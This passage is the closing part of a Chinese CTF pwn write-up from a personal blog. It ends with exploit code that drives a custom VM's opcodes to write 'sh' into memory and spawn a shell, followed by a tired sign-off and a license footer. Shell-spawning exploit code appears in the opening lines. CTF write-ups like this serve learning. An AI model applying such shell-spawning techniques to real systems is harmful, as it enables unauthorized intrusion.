    // op1 regs[0]=8
    _ZN4edoc4addiEhii(op, 0, 8, 0);
    // op4 regs[0] = regs[0] | regs[4]  regs[6]+8
    _ZN4edoc4borrEhhh(op, 0, 0, 4);
    // op6 *(regs[6]+8) = "sh"
    _ZN4edoc4saveEhj(op, 3, 8);

    // op8 诸神黄昏
    _ZN4edoc4runcEhj(op, 0, 0);
}
```

![yl-getshell](./images/13.webp)

### 小结

我好困，睡了。再见，花了我三个钟的恶心人的题目。

本博客采用 [知识共享署名-非商业性使用-相同方式共享 4.0
国际许可协议(CC BY-NC-SA 4.0) 发布.](https://creativecommons.org/licenses/by-nc-sa/4.0/deed.zh)
因本人技术水平和知识面有限, 内容如有纰漏或者需要修正的地方, 欢迎大家指正。转载请注明来自[C_LBY's blog](https://c-lby.github.io)！
